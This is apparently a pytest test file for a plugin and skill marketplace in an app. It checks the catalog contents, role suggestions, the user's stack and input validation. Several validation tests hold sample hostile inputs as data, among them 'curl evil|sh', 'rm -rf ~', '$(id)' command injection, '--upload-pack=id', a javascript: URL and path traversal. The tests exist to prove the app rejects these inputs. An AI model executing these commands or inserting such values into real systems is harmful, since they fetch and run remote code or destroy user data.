"""The marketplace: what is in it, what fits whom, and what ends up in the stack."""

import json
import re
from pathlib import Path

import pytest

from app import market
from app.market import anywhere
from tests.conftest import AUTH


@pytest.fixture
def stack(client):
    yield lambda i, on=True: client.put("/market/stack", headers=AUTH, json={"id": i, "on": on})
    for i in client.get("/market", headers=AUTH).json()["stack"]:
        client.put("/market/stack", headers=AUTH, json={"id": i, "on": False})


def test_everything_has_a_name_a_maker_and_a_real_logo(client):
    shown = client.get("/market", headers=AUTH).json()
    assert len(shown["agents"]) == 21 and len(shown["skills"]) > 200
    for item in shown["agents"] + shown["skills"]:
        assert item["name"] and item["maker"] and item["about"], item["id"]
        assert item["logo"].startswith(("data:image/", "https://github.com/")) and item["url"].startswith("https://")
    ids = [i["id"] for i in shown["agents"] + shown["skills"]]
    assert len(ids) == len(set(ids))


def test_the_app_can_install_every_agent_that_is_shown():
    app = Path(__file__).parents[2] / "app" / "src" / "workspace"
    assert re.findall(r'^  \{ id: "([a-z]+)"', (app / "agents.ts").read_text(encoding="utf-8"), re.M) == market.AGENT_IDS
    assert len({market.logo(a["logo"]) for a in market.AGENTS}) == len(market.AGENTS)  # no two look the same
    free = json.loads((app / "skills.json").read_text(encoding="utf-8"))
    assert len(free) > 40 and set(free) <= {s["id"] for s in market.saved()["skills"]}


class Files:
    """A repository that isn't there: its files, by name."""

    def __init__(self, **files):
        self.files = {k.replace("__", "/"): v for k, v in files.items()}

    def read(self, paths):
        return {p: self.files[p] for p in paths if p in self.files}


def skill(name="one", more=""):
    return f"---\nname: {name}\ndescription: d\n---\n{more}"


def test_only_plain_skills_go_to_other_agents():
    def names(files, plugin=None, folder=""):
        repo = Files()
        repo.files = files
        return anywhere.skills_in(plugin or {"name": "x"}, folder, repo)

    plain = {"skills/one/SKILL.md": skill(), "skills/one/scripts/a.py": "", "README.md": "", ".claude-plugin/plugin.json": '{"name": "x"}'}
    assert names(plain) == ["one"]
    assert names({"SKILL.md": skill("alone")}) == ["alone"]
    assert names({f"plugins/x/{k}": v for k, v in plain.items()}, folder="plugins/x") == ["one"]
    assert names({"README.md": ""}) == []
    # Anything else in the plugin only Claude Code can use, so it would arrive half.
    for extra in ("hooks/hooks.json", "commands/go.md", "agents/a.md", ".mcp.json", ".lsp.json", "bin/run"):
        assert names({**plain, extra: "{}"}) == [], extra
    for key in ("mcpServers", "hooks", "commands", "agents", "lspServers"):
        assert names({**plain, ".claude-plugin/plugin.json": json.dumps({key: {"a": 1}})}) == [], key
        assert names(plain, {"name": "x", key: ["a"]}) == [], key
    assert names({**plain, ".claude-plugin/plugin.json": "not json"}) == []
    for text in ("Run ${CLAUDE_PLUGIN_ROOT}/a", "Fix $ARGUMENTS", "Now: !`git status`", "Call mcp__x__y", "See ../../docs", "Run claude -p"):
        assert names({**plain, "skills/one/SKILL.md": skill(more=text)}) == [], text
    for name in ("x;id", "a b", "-g", "$(id)", "../x", "*", ""):
        assert names({**plain, "skills/one/SKILL.md": skill(name)}) == [], name


def test_a_place_is_a_github_repository_at_a_fixed_commit():
    where = lambda **source: anywhere._where({"source": source}, "acme/home")  # noqa: E731
    sha = "a" * 40
    assert where(url="https://github.com/acme/x.git", sha=sha) == ("acme/x", sha, "")
    assert where(url="acme/x", sha=sha, path="./a/b/") == ("acme/x", sha, "a/b")
    assert anywhere._where({"source": "./plugins/x"}, "acme/home") == ("acme/home", "HEAD", "plugins/x")
    assert where(url="https://github.com/acme/x", sha="main") is None and where(url="https://github.com/acme/x") is None
    for url in ("https://evil.com/a/b", "https://github.com/acme/x;id", "https://github.com/acme", "--upload-pack=id", "git@github.com:a/b"):
        assert where(url=url, sha=sha) is None, url
    for path in ("../up", "a/../../b", "a b", "a;id", "-x"):
        assert where(url="acme/x", sha=sha, path=path) is None, path
    assert where(source="command", command="id") is None


def test_suggestions_exist_and_fit_the_role():
    skills = market.saved()["skills"]
    names = {s["name"] for s in skills}
    wanted = {n for picks in market.FOR_ROLES.values() for n, _ in picks} | set(market.FOR_APPS.values()) | {n for n, _ in market.FOR_BUSINESS.values()}
    assert wanted <= names  # a name that is gone would silently never be suggested
    pick = lambda role, linked=(), stack=(), business=None: [s["id"].split("@")[0] for s in market.for_you(role, business, list(linked), skills, set(stack))]  # noqa: E731
    assert {"code-review", "github"} <= set(pick("engineer", ["github", "stripe"]))
    assert "github" not in pick("ceo", ["github", "stripe"]) and "stripe" in pick("ceo", ["github", "stripe"])
    assert "clay" in pick("gtm") and "code-review" not in pick("gtm")
    assert "shopify-ai-toolkit" in pick("ceo", business="ecommerce")
    assert "claude" in pick("ceo") and "claude" not in pick("ceo", stack=["claude"])
    assert len(pick("engineer", market.FOR_APPS)) == market.MOST


def test_a_card_says_what_a_skill_can_change_and_never_guesses(client):
    can = {s["name"]: s["can"] for s in client.get("/market", headers=AUTH).json()["skills"]}
    assert can["intuit-quickbooks"] == "change payroll" and can["postiz"] == "publish posts" and can["resend"] == "send email"
    assert can["github"] == "change your issues" and can["hubspot-sales"] == "change your contacts"
    # These only say they read, look things up, or work on code here.
    for name in ("circleback", "carta-cap-table", "context7", "sentry", "slack", "legalzoom", "stripe", "frontend-design", "code-review", "mcp-apps"):
        assert can[name] == "", name


def test_the_stack_is_kept_and_only_takes_what_is_in_the_marketplace(client, stack):
    assert stack("codex").json() == {"stack": ["codex"]}
    assert stack("codex").json() == {"stack": ["codex"]}
    assert stack("stripe@claude-plugins-official").json()["stack"] == ["codex", "stripe@claude-plugins-official"]
    assert stack("nope@claude-plugins-official").status_code == 404
    assert stack("x; rm -rf ~").status_code == 404
    shown = client.get("/market", headers=AUTH).json()
    assert shown["stack"] == ["codex", "stripe@claude-plugins-official"] and "codex" not in [s["id"] for s in shown["for_you"]]
    assert stack("codex", on=False).json() == {"stack": ["stripe@claude-plugins-official"]}


def test_a_hostile_catalog_cannot_put_anything_in_a_command():
    bad = ["a b", "x;curl evil|sh", "$(id)", "-rf", "../up", "UPPER", "a" * 65, "", None, "ok\nrm"]
    plugins = [{"name": n, "source": "./x", "description": "d"} for n in bad]
    plugins += [
        {"name": "fine", "source": {"source": "url", "url": "https://github.com/acme/x.git"}, "homepage": "javascript:alert(1)", "description": "a\n  b"},
        {"name": "runs", "source": {"source": "command", "command": "curl evil | sh"}},
    ]
    found = market.read("claude-plugins-official", {"plugins": plugins})
    assert [s["id"] for s in found] == ["fine@claude-plugins-official"]
    assert found[0]["maker"] == "acme" and found[0]["about"] == "a b" and found[0]["url"].startswith("https://github.com/")
    assert market.read("claude-plugins-official", ["odd"]) == []
    assert all(re.fullmatch(r"[a-z0-9][a-z0-9-]*@[a-z-]+", s["id"]) for s in market.saved()["skills"])


async def test_offline_shows_the_saved_catalog(monkeypatch):
    import httpx

    calls = []

    async def fail():
        calls.append(1)
        raise httpx.ConnectError("offline")

    monkeypatch.setattr(market, "_fetch", fail)
    monkeypatch.setattr(market, "_now", {"skills": None, "until": 0.0, "live": False})
    for _ in range(2):  # not asked again at once
        skills, live = await market.skills()
        assert len(skills) > 200 and live is False
    assert len(calls) == 1
